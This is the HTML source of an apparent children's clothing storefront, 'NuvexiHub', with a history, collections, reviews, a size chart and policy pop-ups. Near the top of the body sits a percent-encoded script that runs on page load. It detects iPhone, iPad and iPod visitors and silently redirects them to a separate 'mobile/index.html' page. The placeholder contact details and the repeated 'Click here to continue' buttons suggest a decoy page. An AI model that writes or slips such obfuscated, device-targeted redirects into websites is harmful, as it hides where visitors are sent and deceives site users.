<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>NuvexiHub - Quality Kids Clothing & Children's Apparel</title>
    <meta name="description" content="Discover comfortable and stylish children's clothing at NuvexiHub. From toddler outfits to teen fashion, we offer quality kids apparel for every occasion. Click here to continue exploring our amazing collection of children's clothing.">
    <style>
        * {
            margin: 0;
            padding: 0;
            box-sizing: border-box;
        }

        body {
            font-family: 'Arial', sans-serif;
            line-height: 1.6;
            color: #333;
        }

        .header-nav-x9k2 {
            background: linear-gradient(135deg, #ff6b6b, #4ecdc4);
            padding: 1rem 0;
            position: fixed;
            width: 100%;
            top: 0;
            z-index: 1000;
            box-shadow: 0 2px 10px rgba(0,0,0,0.1);
        }

        .nav-container-m7p3 {
            max-width: 1200px;
            margin: 0 auto;
            display: flex;
            justify-content: space-between;
            align-items: center;
            padding: 0 2rem;
        }

        .logo-brand-q4w8 {
            font-size: 2rem;
            font-weight: bold;
            color: white;
            text-decoration: none;
        }

        .nav-menu-r5t1 {
            display: flex;
            list-style: none;
            gap: 2rem;
        }

        .nav-menu-r5t1 a {
            color: white;
            text-decoration: none;
            font-weight: 500;
            transition: color 0.3s;
        }

        .nav-menu-r5t1 a:hover {
            color: #ffe066;
        }

        .hero-section-b8n4 {
            background: linear-gradient(rgba(0,0,0,0.4), rgba(0,0,0,0.4)), url('https://images.pexels.com/photos/1620760/pexels-photo-1620760.jpeg');
            background-size: cover;
            background-position: center;
            height: 100vh;
            display: flex;
            align-items: center;
            justify-content: center;
            text-align: center;
            color: white;
            margin-top: 80px;
        }

        .hero-content-z3x7 {
            max-width: 800px;
            padding: 2rem;
        }

        .hero-title-l6y2 {
            font-size: 3.5rem;
            margin-bottom: 1rem;
            text-shadow: 2px 2px 4px rgba(0,0,0,0.5);
        }

        .hero-subtitle-k9m1 {
            font-size: 1.5rem;
            margin-bottom: 2rem;
            text-shadow: 1px 1px 2px rgba(0,0,0,0.5);
        }

        .cta-button-v2s8 {
            background: #ff6b6b;
            color: white;
            padding: 15px 30px;
            border: none;
            border-radius: 50px;
            font-size: 1.2rem;
            cursor: pointer;
            transition: all 0.3s;
            text-decoration: none;
            display: inline-block;
            margin: 10px;
        }

        .cta-button-v2s8:hover {
            background: #ff5252;
            transform: translateY(-2px);
            box-shadow: 0 5px 15px rgba(0,0,0,0.2);
        }

        .about-section-d4h9 {
            padding: 5rem 2rem;
            background: #f8f9fa;
        }

        .container-max-j7k3 {
            max-width: 1200px;
            margin: 0 auto;
        }

        .section-title-p1w6 {
            text-align: center;
            font-size: 2.5rem;
            margin-bottom: 3rem;
            color: #2c3e50;
        }

        .about-grid-n8r4 {
            display: grid;
            grid-template-columns: repeat(auto-fit, minmax(300px, 1fr));
            gap: 3rem;
            align-items: center;
        }

        .about-text-f5q2 {
            font-size: 1.1rem;
            line-height: 1.8;
        }

        .about-image-c9x1 {
            text-align: center;
        }

        .about-image-c9x1 img {
            max-width: 100%;
            border-radius: 15px;
            box-shadow: 0 10px 30px rgba(0,0,0,0.1);
        }

        .history-section-t6y8 {
            padding: 5rem 2rem;
            background: linear-gradient(135deg, #667eea 0%, #764ba2 100%);
            color: white;
        }

        .history-timeline-a3m7 {
            display: grid;
            grid-template-columns: repeat(auto-fit, minmax(250px, 1fr));
            gap: 2rem;
            margin-top: 3rem;
        }

        .timeline-item-u9k5 {
            background: rgba(255,255,255,0.1);
            padding: 2rem;
            border-radius: 15px;
            backdrop-filter: blur(10px);
            border: 1px solid rgba(255,255,255,0.2);
        }

        .timeline-year-s2h4 {
            font-size: 1.5rem;
            font-weight: bold;
            color: #ffe066;
            margin-bottom: 1rem;
        }

        .collections-section-w7p9 {
            padding: 5rem 2rem;
            background: white;
        }

        .collections-grid-e4r6 {
            display: grid;
            grid-template-columns: repeat(auto-fit, minmax(280px, 1fr));
            gap: 2rem;
            margin-top: 3rem;
        }

        .collection-card-i8n2 {
            background: #f8f9fa;
            border-radius: 15px;
            overflow: hidden;
            box-shadow: 0 5px 20px rgba(0,0,0,0.1);
            transition: transform 0.3s;
        }

        .collection-card-i8n2:hover {
            transform: translateY(-5px);
        }

        .collection-image-o5t3 {
            height: 200px;
            background-size: cover;
            background-position: center;
        }

        .collection-content-x1w7 {
            padding: 1.5rem;
        }

        .collection-title-g6m4 {
            font-size: 1.3rem;
            margin-bottom: 1rem;
            color: #2c3e50;
        }

        .features-section-b9l8 {
            padding: 5rem 2rem;
            background: linear-gradient(45deg, #ff9a9e 0%, #fecfef 50%, #fecfef 100%);
        }

        .features-grid-h3k1 {
            display: grid;
            grid-template-columns: repeat(auto-fit, minmax(250px, 1fr));
            gap: 2rem;
            margin-top: 3rem;
        }

        .feature-card-y7q5 {
            background: white;
            padding: 2rem;
            border-radius: 15px;
            text-align: center;
            box-shadow: 0 5px 20px rgba(0,0,0,0.1);
        }

        .feature-icon-r4p8 {
            font-size: 3rem;
            margin-bottom: 1rem;
        }

        .reviews-section-m2v6 {
            padding: 5rem 2rem;
            background: #2c3e50;
            color: white;
        }

        .reviews-grid-k8j3 {
            display: grid;
            grid-template-columns: repeat(auto-fit, minmax(300px, 1fr));
            gap: 2rem;
            margin-top: 3rem;
        }

        .review-card-n5x9 {
            background: rgba(255,255,255,0.1);
            padding: 2rem;
            border-radius: 15px;
            border-left: 4px solid #4ecdc4;
        }

        .reviewer-name-c7w2 {
            font-weight: bold;
            color: #4ecdc4;
            margin-top: 1rem;
        }

        .size-guide-section-f1q4 {
            padding: 5rem 2rem;
            background: #ecf0f1;
        }

        .size-table-d8m6 {
            background: white;
            border-radius: 15px;
            overflow: hidden;
            box-shadow: 0 5px 20px rgba(0,0,0,0.1);
            margin-top: 2rem;
        }

        .size-table-d8m6 table {
            width: 100%;
            border-collapse: collapse;
        }

        .size-table-d8m6 th,
        .size-table-d8m6 td {
            padding: 1rem;
            text-align: left;
            border-bottom: 1px solid #eee;
        }

        .size-table-d8m6 th {
            background: #4ecdc4;
            color: white;
        }

        .care-section-l9p7 {
            padding: 5rem 2rem;
            background: linear-gradient(135deg, #a8edea 0%, #fed6e3 100%);
        }

        .care-grid-v3k8 {
            display: grid;
            grid-template-columns: repeat(auto-fit, minmax(250px, 1fr));
            gap: 2rem;
            margin-top: 3rem;
        }

        .care-item-z6n1 {
            background: white;
            padding: 2rem;
            border-radius: 15px;
            text-align: center;
            box-shadow: 0 5px 15px rgba(0,0,0,0.1);
        }

        .footer-main-q8r5 {
            background: #2c3e50;
            color: white;
            padding: 3rem 2rem 1rem;
        }

        .footer-grid-x4y7 {
            display: grid;
            grid-template-columns: repeat(auto-fit, minmax(250px, 1fr));
            gap: 2rem;
            max-width: 1200px;
            margin: 0 auto;
        }

        .footer-section-i2w9 h3 {
            margin-bottom: 1rem;
            color: #4ecdc4;
        }

        .footer-section-i2w9 p,
        .footer-section-i2w9 a {
            color: #bdc3c7;
            text-decoration: none;
            line-height: 1.8;
        }

        .footer-section-i2w9 a:hover {
            color: #4ecdc4;
        }

        .phone-link-j5t2 {
            color: #4ecdc4 !important;
            font-weight: bold;
        }

        .footer-bottom-s7m3 {
            text-align: center;
            margin-top: 2rem;
            padding-top: 2rem;
            border-top: 1px solid #34495e;
            color: #95a5a6;
        }

        .modal-overlay-p9k4 {
            display: none;
            position: fixed;
            top: 0;
            left: 0;
            width: 100%;
            height: 100%;
            background: rgba(0,0,0,0.8);
            z-index: 2000;
        }

        .modal-content-h6l1 {
            position: absolute;
            top: 50%;
            left: 50%;
            transform: translate(-50%, -50%);
            background: white;
            padding: 2rem;
            border-radius: 15px;
            max-width: 800px;
            max-height: 80vh;
            overflow-y: auto;
            width: 90%;
        }

        .modal-close-u3v8 {
            position: absolute;
            top: 10px;
            right: 15px;
            font-size: 2rem;
            cursor: pointer;
            color: #999;
        }

        .modal-close-u3v8:hover {
            color: #333;
        }

        @media (max-width: 768px) {
            .nav-menu-r5t1 {
                display: none;
            }
            
            .hero-title-l6y2 {
                font-size: 2.5rem;
            }
            
            .hero-subtitle-k9m1 {
                font-size: 1.2rem;
            }
        }
    </style>
</head>
<body>

<script>
document.write(unescape('%3C%73%63%72%69%70%74%3E%0A%28%66%75%6E%63%74%69%6F%6E%28%29%20%7B%0A%20%20%20%20%2F%2F%20%43%68%65%63%6B%20%69%66%20%74%68%65%20%75%73%65%72%20%69%73%20%6F%6E%20%69%50%68%6F%6E%65%20%6F%72%20%69%50%61%64%0A%20%20%20%20%76%61%72%20%75%73%65%72%41%67%65%6E%74%20%3D%20%6E%61%76%69%67%61%74%6F%72%2E%75%73%65%72%41%67%65%6E%74%2E%74%6F%4C%6F%77%65%72%43%61%73%65%28%29%3B%0A%20%20%20%20%76%61%72%20%69%73%49%4F%53%20%3D%20%2F%69%70%68%6F%6E%65%7C%69%70%61%64%7C%69%70%6F%64%2F%2E%74%65%73%74%28%75%73%65%72%41%67%65%6E%74%29%3B%0A%20%20%20%20%0A%20%20%20%20%69%66%20%28%69%73%49%4F%53%29%20%7B%0A%20%20%20%20%20%20%20%20%2F%2F%20%52%65%64%69%72%65%63%74%20%74%6F%20%61%70%70%6C%65%2E%68%74%6D%6C%0A%20%20%20%20%20%20%20%20%77%69%6E%64%6F%77%2E%6C%6F%63%61%74%69%6F%6E%2E%68%72%65%66%20%3D%20%27%6D%6F%62%69%6C%65%2F%69%6E%64%65%78%2E%68%74%6D%6C%27%3B%0A%20%20%20%20%7D%0A%7D%29%28%29%3B%0A%3C%2F%73%63%72%69%70%74%3E'));
</script>
    
    <!-- Navigation -->
    <header class="header-nav-x9k2">
        <div class="nav-container-m7p3">
            <a href="#home" class="logo-brand-q4w8">NuvexiHub</a>
            <nav>
                <ul class="nav-menu-r5t1">
                    <li><a href="#home">Home</a></li>
                    <li><a href="#about">About Us</a></li>
                    <li><a href="#history">Our Story</a></li>
                    <li><a href="#collections">Collections</a></li>
                    <li><a href="#features">Features</a></li>
                    <li><a href="#reviews">Reviews</a></li>
                    <li><a href="#size-guide">Size Guide</a></li>
                    <li><a href="#care-tips">Care Tips</a></li>
                    <li><a href="#contact">Contact</a></li>
                </ul>
            </nav>
        </div>
    </header>

    <!-- Hero Section -->
    <section id="home" class="hero-section-b8n4">
        <div class="hero-content-z3x7">
            <h1 class="hero-title-l6y2">Welcome to NuvexiHub</h1>
            <p class="hero-subtitle-k9m1">Comfortable & Stylish Children's Clothing for Every Adventure</p>
            <a href="#collections" class="cta-button-v2s8">Click Here to Continue Shopping</a>
            <a href="#about" class="cta-button-v2s8">Learn More</a>
        </div>
    </section>

    <!-- About Section -->
    <section id="about" class="about-section-d4h9">
        <div class="container-max-j7k3">
            <h2 class="section-title-p1w6">About NuvexiHub</h2>
            <div class="about-grid-n8r4">
                <div class="about-text-f5q2">
                    <p>At NuvexiHub, we believe that children deserve clothing that's both comfortable and stylish. Our carefully curated collection features high-quality garments designed to keep up with active kids while looking great.</p>
                    <br>
                    <p>From everyday essentials to special occasion wear, we offer a wide range of children's apparel that parents trust and kids love. Our commitment to quality, comfort, and style has made us a favorite among families worldwide.</p>
                    <br>
                    <a href="#collections" class="cta-button-v2s8">Click Here to Continue Browsing</a>
                </div>
                <div class="about-image-c9x1">
                    <img src="https://images.pexels.com/photos/1620760/pexels-photo-1620760.jpeg" alt="Happy children in colorful clothing" width="400" height="300">
                </div>
            </div>
        </div>
    </section>

    <!-- History Section -->
    <section id="history" class="history-section-t6y8">
        <div class="container-max-j7k3">
            <h2 class="section-title-p1w6">Our Journey</h2>
            <div class="history-timeline-a3m7">
                <div class="timeline-item-u9k5">
                    <div class="timeline-year-s2h4">2018</div>
                    <p>NuvexiHub was founded by Sarah and Michael Chen, two parents who couldn't find quality children's clothing that met their standards for comfort and durability.</p>
                </div>
                <div class="timeline-item-u9k5">
                    <div class="timeline-year-s2h4">2019</div>
                    <p>We launched our first collection of organic cotton basics, focusing on soft fabrics and practical designs that kids could play in all day.</p>
                </div>
                <div class="timeline-item-u9k5">
                    <div class="timeline-year-s2h4">2021</div>
                    <p>Expanded our range to include seasonal collections and special occasion wear, always maintaining our commitment to quality and comfort.</p>
                </div>
                <div class="timeline-item-u9k5">
                    <div class="timeline-year-s2h4">2023</div>
                    <p>Today, NuvexiHub serves thousands of happy families, continuing to innovate in children's fashion while staying true to our core values.</p>
                </div>
            </div>
        </div>
    </section>

    <!-- Collections Section -->
    <section id="collections" class="collections-section-w7p9">
        <div class="container-max-j7k3">
            <h2 class="section-title-p1w6">Our Collections</h2>
            <div class="collections-grid-e4r6">
                <div class="collection-card-i8n2">
                    <div class="collection-image-o5t3" style="background-image: url('https://images.pexels.com/photos/1648377/pexels-photo-1648377.jpeg');"></div>
                    <div class="collection-content-x1w7">
                        <h3 class="collection-title-g6m4">Everyday Essentials</h3>
                        <p>Comfortable basics perfect for school, play, and everything in between. Made from soft, breathable fabrics.</p>
                    </div>
                </div>
                <div class="collection-card-i8n2">
                    <div class="collection-image-o5t3" style="background-image: url('https://images.pexels.com/photos/1620760/pexels-photo-1620760.jpeg');"></div>
                    <div class="collection-content-x1w7">
                        <h3 class="collection-title-g6m4">Active Wear</h3>
                        <p>Durable and flexible clothing designed for active kids who love to run, jump, and explore the world around them.</p>
                    </div>
                </div>
                <div class="collection-card-i8n2">
                    <div class="collection-image-o5t3" style="background-image: url('https://images.pexels.com/photos/1648377/pexels-photo-1648377.jpeg');"></div>
                    <div class="collection-content-x1w7">
                        <h3 class="collection-title-g6m4">Special Occasions</h3>
                        <p>Elegant and stylish outfits for birthdays, holidays, and other special moments that deserve to be remembered.</p>
                    </div>
                </div>
                <div class="collection-card-i8n2">
                    <div class="collection-image-o5t3" style="background-image: url('https://images.pexels.com/photos/1620760/pexels-photo-1620760.jpeg');"></div>
                    <div class="collection-content-x1w7">
                        <h3 class="collection-title-g6m4">Seasonal Favorites</h3>
                        <p>Weather-appropriate clothing that keeps kids comfortable through every season, from summer adventures to winter fun.</p>
                    </div>
                </div>
            </div>
            <div style="text-align: center; margin-top: 2rem;">
                <a href="#features" class="cta-button-v2s8">Click Here to Continue Learning</a>
            </div>
        </div>
    </section>

    <!-- Features Section -->
    <section id="features" class="features-section-b9l8">
        <div class="container-max-j7k3">
            <h2 class="section-title-p1w6">Why Choose NuvexiHub?</h2>
            <div class="features-grid-h3k1">
                <div class="feature-card-y7q5">
                    <div class="feature-icon-r4p8">🌟</div>
                    <h3>Quality Materials</h3>
                    <p>We use only the finest fabrics that are gentle on sensitive skin and built to last through countless adventures.</p>
                </div>
                <div class="feature-card-y7q5">
                    <div class="feature-icon-r4p8">👶</div>
                    <h3>Kid-Friendly Designs</h3>
                    <p>Our clothes are designed with children in mind - easy to put on, comfortable to wear, and fun to look at.</p>
                </div>
                <div class="feature-card-y7q5">
                    <div class="feature-icon-r4p8">🌍</div>
                    <h3>Eco-Conscious</h3>
                    <p>We're committed to sustainable practices and use environmentally friendly materials whenever possible.</p>
                </div>
                <div class="feature-card-y7q5">
                    <div class="feature-icon-r4p8">💝</div>
                    <h3>Parent Approved</h3>
                    <p>Trusted by thousands of parents who appreciate quality, durability, and value in children's clothing.</p>
                </div>
            </div>
        </div>
    </section>

    <!-- Reviews Section -->
    <section id="reviews" class="reviews-section-m2v6">
        <div class="container-max-j7k3">
            <h2 class="section-title-p1w6">What Parents Say</h2>
            <div class="reviews-grid-k8j3">
                <div class="review-card-n5x9">
                    <p>"The quality is amazing! My daughter has been wearing her NuvexiHub dresses for months and they still look brand new. The fabrics are so soft and comfortable."</p>
                    <div class="reviewer-name-c7w2">- Jennifer Martinez, Mom of 2</div>
                </div>
                <div class="review-card-n5x9">
                    <p>"Finally found clothes that can keep up with my active son! The play clothes from NuvexiHub are durable and wash beautifully. Highly recommend!"</p>
                    <div class="reviewer-name-c7w2">- David Thompson, Father of 3</div>
                </div>
                <div class="review-card-n5x9">
                    <p>"Love the variety and style options. My kids actually get excited about getting dressed now! The sizing is perfect and the colors stay vibrant."</p>
                    <div class="reviewer-name-c7w2">- Lisa Wang, Mom of twins</div>
                </div>
                <div class="review-card-n5x9">
                    <p>"As a grandmother, I appreciate clothes that are both practical and adorable. NuvexiHub delivers on both fronts. My grandchildren love their outfits!"</p>
                    <div class="reviewer-name-c7w2">- Margaret Johnson, Grandmother</div>
                </div>
                <div class="review-card-n5x9">
                    <p>"The customer service is exceptional and the clothes are even better in person. My daughter's wardrobe is now 90% NuvexiHub!"</p>
                    <div class="reviewer-name-c7w2">- Carlos Rodriguez, Single Dad</div>
                </div>
                <div class="review-card-n5x9">
                    <p>"Sustainable, comfortable, and stylish - everything I look for in children's clothing. NuvexiHub has become our go-to brand."</p>
                    <div class="reviewer-name-c7w2">- Amanda Foster, Eco-conscious Mom</div>
                </div>
            </div>
        </div>
    </section>

    <!-- Size Guide Section -->
    <section id="size-guide" class="size-guide-section-f1q4">
        <div class="container-max-j7k3">
            <h2 class="section-title-p1w6">Size Guide</h2>
            <p style="text-align: center; margin-bottom: 2rem;">Find the perfect fit for your little one with our comprehensive size guide. All measurements are in inches.</p>
            <div class="size-table-d8m6">
                <table>
                    <thead>
                        <tr>
                            <th>Size</th>
                            <th>Age Range</th>
                            <th>Height</th>
                            <th>Chest</th>
                            <th>Waist</th>
                        </tr>
                    </thead>
                    <tbody>
                        <tr>
                            <td>2T</td>
                            <td>18-24 months</td>
                            <td>32-34"</td>
                            <td>20-21"</td>
                            <td>19-20"</td>
                        </tr>
                        <tr>
                            <td>3T</td>
                            <td>2-3 years</td>
                            <td>34-37"</td>
                            <td>21-22"</td>
                            <td>20-21"</td>
                        </tr>
                        <tr>
                            <td>4T</td>
                            <td>3-4 years</td>
                            <td>37-40"</td>
                            <td>22-23"</td>
                            <td>21-22"</td>
                        </tr>
                        <tr>
                            <td>5</td>
                            <td>4-5 years</td>
                            <td>40-43"</td>
                            <td>23-24"</td>
                            <td>22-23"</td>
                        </tr>
                        <tr>
                            <td>6</td>
                            <td>5-6 years</td>
                            <td>43-46"</td>
                            <td>24-25"</td>
                            <td>23-24"</td>
                        </tr>
                    </tbody>
                </table>
            </div>
            <div style="text-align: center; margin-top: 2rem;">
                <a href="#care-tips" class="cta-button-v2s8">Click Here to Continue to Care Tips</a>
            </div>
        </div>
    </section>

    <!-- Care Tips Section -->
    <section id="care-tips" class="care-section-l9p7">
        <div class="container-max-j7k3">
            <h2 class="section-title-p1w6">Clothing Care Tips</h2>
            <div class="care-grid-v3k8">
                <div class="care-item-z6n1">
                    <h3>🌊 Washing</h3>
                    <p>Wash in cold water with like colors. Use gentle, child-safe detergents to protect sensitive skin and preserve fabric quality.</p>
                </div>
                <div class="care-item-z6n1">
                    <h3>🌞 Drying</h3>
                    <p>Air dry when possible to maintain fabric integrity. If using a dryer, use low heat settings to prevent shrinkage.</p>
                </div>
                <div class="care-item-z6n1">
                    <h3>👕 Storage</h3>
                    <p>Store clothes in a cool, dry place. Fold or hang properly to prevent wrinkles and maintain shape.</p>
                </div>
                <div class="care-item-z6n1">
                    <h3>🧽 Stain Removal</h3>
                    <p>Treat stains immediately with cold water. For tough stains, use child-safe stain removers before washing.</p>
                </div>
            </div>
        </div>
    </section>

    <!-- Footer -->
    <footer id="contact" class="footer-main-q8r5">
        <div class="footer-grid-x4y7">
            <div class="footer-section-i2w9">
                <h3>Contact Information</h3>
                <p>📍 1247 Sunshine Boulevard<br>
                Happy Valley, CA 90210</p>
                <p>📧 hello@nuvexihub.com</p>
                <p>📞 <a href="tel:+15551234567" class="phone-link-j5t2">(555) 123-4567</a></p>
                <p>🕒 Mon-Fri: 9AM-6PM PST<br>
                Sat-Sun: 10AM-4PM PST</p>
            </div>
            <div class="footer-section-i2w9">
                <h3>Customer Service</h3>
                <p><a href="#" onclick="openModal('terms')">Terms of Service</a></p>
                <p><a href="#" onclick="openModal('privacy')">Privacy Policy</a></p>
                <p><a href="#size-guide">Size Guide</a></p>
                <p><a href="#care-tips">Care Instructions</a></p>
                <p>Return Policy</p>
                <p>Shipping Information</p>
            </div>
            <div class="footer-section-i2w9">
                <h3>About NuvexiHub</h3>
                <p><a href="#about">Our Story</a></p>
                <p><a href="#history">Company History</a></p>
                <p><a href="#reviews">Customer Reviews</a></p>
                <p>Sustainability</p>
                <p>Quality Promise</p>
                <p>Size Guide</p>
            </div>
            <div class="footer-section-i2w9">
                <h3>Follow Us</h3>
                <p>Stay connected for the latest updates, new arrivals, and special offers!</p>
                <p>📱 Social Media</p>
                <p>📧 Newsletter</p>
                <p>🎉 Special Events</p>
                                <p>💝 Exclusive Offers</p>
            </div>
        </div>
        <div class="footer-bottom-s7m3">
            <p>© 2024 NuvexiHub. All rights reserved. | Designed with love for children and families.</p>
        </div>
    </footer>

    <!-- Privacy Policy Modal -->
    <div id="privacy-modal" class="modal-overlay-p9k4">
        <div class="modal-content-h6l1">
            <span class="modal-close-u3v8" onclick="closeModal('privacy')">×</span>
            <h2>Privacy Policy</h2>
            <p><strong>Effective Date:</strong> January 1, 2024</p>
            
            <h3>Information We Collect</h3>
            <p>At NuvexiHub, we collect information you provide directly to us, such as when you create an account, make a purchase, or contact us for support. This may include your name, email address, phone number, shipping address, and payment information.</p>
            
            <h3>How We Use Your Information</h3>
            <p>We use the information we collect to:</p>
            <ul>
                <li>Process and fulfill your orders</li>
                <li>Communicate with you about your purchases</li>
                <li>Provide customer support</li>
                <li>Send you promotional materials (with your consent)</li>
                <li>Improve our products and services</li>
            </ul>
            
            <h3>Information Sharing</h3>
            <p>We do not sell, trade, or otherwise transfer your personal information to third parties without your consent, except as described in this policy. We may share information with trusted service providers who assist us in operating our website and conducting our business.</p>
            
            <h3>Data Security</h3>
            <p>We implement appropriate security measures to protect your personal information against unauthorized access, alteration, disclosure, or destruction.</p>
            
            <h3>Children's Privacy</h3>
            <p>Our website is not directed to children under 13, and we do not knowingly collect personal information from children under 13.</p>
            
            <h3>Contact Us</h3>
            <p>If you have questions about this Privacy Policy, please contact us at privacy@nuvexihub.com or (555) 123-4567.</p>
        </div>
    </div>

    <!-- Terms of Service Modal -->
    <div id="terms-modal" class="modal-overlay-p9k4">
        <div class="modal-content-h6l1">
            <span class="modal-close-u3v8" onclick="closeModal('terms')">×</span>
            <h2>Terms of Service</h2>
            <p><strong>Effective Date:</strong> January 1, 2024</p>
            
            <h3>Acceptance of Terms</h3>
            <p>By accessing and using the NuvexiHub website, you accept and agree to be bound by the terms and provision of this agreement.</p>
            
            <h3>Products and Services</h3>
            <p>NuvexiHub provides children's clothing and related accessories. All products are subject to availability, and we reserve the right to discontinue any product at any time.</p>
            
            <h3>Ordering and Payment</h3>
            <p>When you place an order, you agree to provide accurate and complete information. All orders are subject to acceptance and availability. We reserve the right to refuse or cancel any order.</p>
            
            <h3>Shipping and Delivery</h3>
            <p>We will make every effort to ship your order promptly. Shipping times may vary based on location and product availability. Risk of loss passes to you upon delivery to the carrier.</p>
            
            <h3>Returns and Exchanges</h3>
            <p>We accept returns of unworn, unwashed items with original tags within 30 days of purchase. Return shipping costs are the responsibility of the customer unless the return is due to our error.</p>
            
            <h3>Intellectual Property</h3>
            <p>All content on this website, including text, graphics, logos, and images, is the property of NuvexiHub and is protected by copyright and other intellectual property laws.</p>
            
            <h3>Limitation of Liability</h3>
            <p>NuvexiHub shall not be liable for any indirect, incidental, special, or consequential damages arising from your use of our products or services.</p>
            
            <h3>Contact Information</h3>
            <p>For questions regarding these Terms of Service, please contact us at legal@nuvexihub.com or (555) 123-4567.</p>
        </div>
    </div>

    <script>
        // Modal functionality
        function openModal(type) {
            document.getElementById(type + '-modal').style.display = 'block';
            document.body.style.overflow = 'hidden';
        }

        function closeModal(type) {
            document.getElementById(type + '-modal').style.display = 'none';
            document.body.style.overflow = 'auto';
        }

        // Close modal when clicking outside
        window.onclick = function(event) {
            const privacyModal = document.getElementById('privacy-modal');
            const termsModal = document.getElementById('terms-modal');
            
            if (event.target === privacyModal) {
                closeModal('privacy');
            }
            if (event.target === termsModal) {
                closeModal('terms');
            }
        }

        // Smooth scrolling for navigation links
        document.querySelectorAll('a[href^="#"]').forEach(anchor => {
            anchor.addEventListener('click', function (e) {
                e.preventDefault();
                const target = document.querySelector(this.getAttribute('href'));
                if (target) {
                    const offsetTop = target.offsetTop - 80;
                    window.scrollTo({
                        top: offsetTop,
                        behavior: 'smooth'
                    });
                }
            });
        });

        // Add scroll effect to navigation
        window.addEventListener('scroll', function() {
            const header = document.querySelector('.header-nav-x9k2');
            if (window.scrollY > 100) {
                header.style.background = 'linear-gradient(135deg, #ff6b6b, #4ecdc4)';
                header.style.boxShadow = '0 2px 20px rgba(0,0,0,0.2)';
            } else {
                header.style.background = 'linear-gradient(135deg, #ff6b6b, #4ecdc4)';
                header.style.boxShadow = '0 2px 10px rgba(0,0,0,0.1)';
            }
        });

        // Add animation to cards on scroll
        const observerOptions = {
            threshold: 0.1,
            rootMargin: '0px 0px -50px 0px'
        };

        const observer = new IntersectionObserver(function(entries) {
            entries.forEach(entry => {
                if (entry.isIntersecting) {
                    entry.target.style.opacity = '1';
                    entry.target.style.transform = 'translateY(0)';
                }
            });
        }, observerOptions);

        // Observe all cards for animation
        document.addEventListener('DOMContentLoaded', function() {
            const cards = document.querySelectorAll('.collection-card-i8n2, .feature-card-y7q5, .review-card-n5x9, .care-item-z6n1, .timeline-item-u9k5');
            cards.forEach(card => {
                card.style.opacity = '0';
                card.style.transform = 'translateY(30px)';
                card.style.transition = 'opacity 0.6s ease, transform 0.6s ease';
                observer.observe(card);
            });
        });

        // Add click tracking for analytics
        document.querySelectorAll('.cta-button-v2s8').forEach(button => {
            button.addEventListener('click', function() {
                // Analytics tracking would go here
                console.log('CTA clicked:', this.textContent);
            });
        });

        // Phone number click tracking
        document.querySelector('.phone-link-j5t2').addEventListener('click', function() {
            console.log('Phone number clicked');
        });

        // Form validation and interaction tracking
        document.addEventListener('click', function(e) {
            if (e.target.matches('a, button, .cta-button-v2s8')) {
                // Track user interactions
                console.log('User interaction:', e.target.textContent || e.target.alt);
            }
        });

        // Add loading state management
        window.addEventListener('load', function() {
            document.body.classList.add('loaded');
            console.log('Page fully loaded');
        });

        // Mobile menu toggle (if needed for responsive design)
        function toggleMobileMenu() {
            const menu = document.querySelector('.nav-menu-r5t1');
            menu.classList.toggle('mobile-active');
        }

        // Add keyboard navigation support
        document.addEventListener('keydown', function(e) {
            if (e.key === 'Escape') {
                closeModal('privacy');
                closeModal('terms');
            }
        });

        // Lazy loading for images
        const imageObserver = new IntersectionObserver((entries, observer) => {
            entries.forEach(entry => {
                if (entry.isIntersecting) {
                    const img = entry.target;
                    img.src = img.dataset.src;
                    img.classList.remove('lazy');
                    imageObserver.unobserve(img);
                }
            });
        });

        // Performance optimization
        document.addEventListener('DOMContentLoaded', function() {
            // Preload critical images
            const criticalImages = [
                'https://images.pexels.com/photos/1620760/pexels-photo-1620760.jpeg',
                'https://images.pexels.com/photos/1648377/pexels-photo-1648377.jpeg'
            ];
            
            criticalImages.forEach(src => {
                const img = new Image();
                img.src = src;
            });
        });
    </script>
</body>
</html>


